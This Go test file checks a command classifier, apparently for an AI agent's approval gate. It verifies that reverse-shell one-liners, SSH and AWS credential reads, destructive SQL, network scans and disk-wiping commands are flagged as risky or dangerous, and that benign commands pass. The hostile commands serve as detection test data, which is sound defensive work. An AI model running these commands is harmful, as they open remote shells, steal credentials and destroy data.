package mechanical

import "testing"

// TestClassifyNSFAOperationalRisks verifies the SingGuard-NSFA-derived risk
// factors (Tables 14–15) are detected as RISKY (routed through the review gate),
// never hard-refused.
func TestClassifyNSFAOperationalRisks(t *testing.T) {
	cases := []struct {
		cmd    string
		factor string
	}{
		{"bash -i >& /dev/tcp/10.0.0.1/4444 0>&1", "reverse_shell"},
		{"nc -e /bin/sh 10.0.0.1 4444", "reverse_shell"},
		{"cat ~/.ssh/id_rsa", "credential_access"},
		{"cp ~/.aws/credentials /tmp/x", "credential_access"},
		{`mysql -e "DROP TABLE users"`, "sql_destructive"},
		{`psql -c "DELETE FROM sessions"`, "sql_destructive"},
		{"sudo rm /var/log/syslog", "privilege_escalation"},
		{"nmap -sV 192.168.1.0/24", "network_scan"},
		{"iptables -F", "network_config"},
		{"route add default gw 10.0.0.1", "network_config"},
		// `yes | cmd` is the legitimate auto-confirm idiom (0.14.20: no longer
		// flagged); the abuse forms are bare `yes` and `yes > file`.
		{"yes > /tmp/fill", "resource_exhaustion"},
	}
	for _, tc := range cases {
		c := classifyDirect(tc.cmd)
		if !containsFactor(c.RiskFactors, tc.factor) {
			t.Errorf("command %q: expected factor %q, got %v", tc.cmd, tc.factor, c.RiskFactors)
		}
		if c.Safety != Risky {
			t.Errorf("command %q: expected Risky, got %s (factors=%v)", tc.cmd, c.Safety, c.RiskFactors)
		}
	}
}

// TestClassifyNSFADangerousAdditions verifies the catastrophic patterns added
// from the NSFA System & Data Destruction class hard-refuse.
func TestClassifyNSFADangerousAdditions(t *testing.T) {
	for _, cmd := range []string{
		"rm -rf /*",
		"rm -rf / --no-preserve-root",
		"dd if=/dev/zero of=/dev/sda",
		"wipefs -a /dev/sdb",
	} {
		if c := classifyDirect(cmd); c.Safety != Dangerous {
			t.Errorf("command %q: expected Dangerous, got %s", cmd, c.Safety)
		}
	}
}

// TestClassifyNSFANoFalsePositives guards the high-frequency benign commands the
// new factors must NOT sweep up.
func TestClassifyNSFANoFalsePositives(t *testing.T) {
	safe := []string{
		"cat /etc/hosts", // read of hosts — NOT network_config
		"git status",     // read-only
		"ls -la ./src",   // read-only
	}
	for _, cmd := range safe {
		if c := classifyDirect(cmd); c.Safety != SafeAutoApprove {
			t.Errorf("benign %q: expected SafeAutoApprove, got %s (factors=%v)", cmd, c.Safety, c.RiskFactors)
		}
	}
	// `npm update` must not be tagged sql_destructive and must stay <= normal.
	if c := classifyDirect("npm update"); containsFactor(c.RiskFactors, "sql_destructive") {
		t.Errorf("npm update wrongly tagged sql_destructive: %v", c.RiskFactors)
	}
}

// TestNeedsApprovalModes pins the review boundary for each mode.
func TestNeedsApprovalModes(t *testing.T) {
	risky := Classification{Safety: Risky}
	normal := Classification{Safety: Normal}
	readonly := Classification{Safety: SafeAutoApprove}

	// unrestricted (危险模式, #145): nothing is reviewed.
	if risky.NeedsApproval("unrestricted") {
		t.Error("危险模式 must not review a risky command")
	}
	// auto: risky reviewed, normal auto-runs (= acceptEdits boundary).
	if !risky.NeedsApproval("auto") {
		t.Error("auto mode must review a risky command")
	}
	if normal.NeedsApproval("auto") {
		t.Error("auto mode must auto-run a normal command")
	}
	// acceptEdits: risky reviewed, normal auto-runs.
	if !risky.NeedsApproval("acceptEdits") || normal.NeedsApproval("acceptEdits") {
		t.Error("acceptEdits boundary wrong")
	}
	// ask (internal/project tightening): normal is reviewed, read-only is not.
	if !normal.NeedsApproval("ask") || readonly.NeedsApproval("ask") {
		t.Error("ask boundary wrong")
	}
}
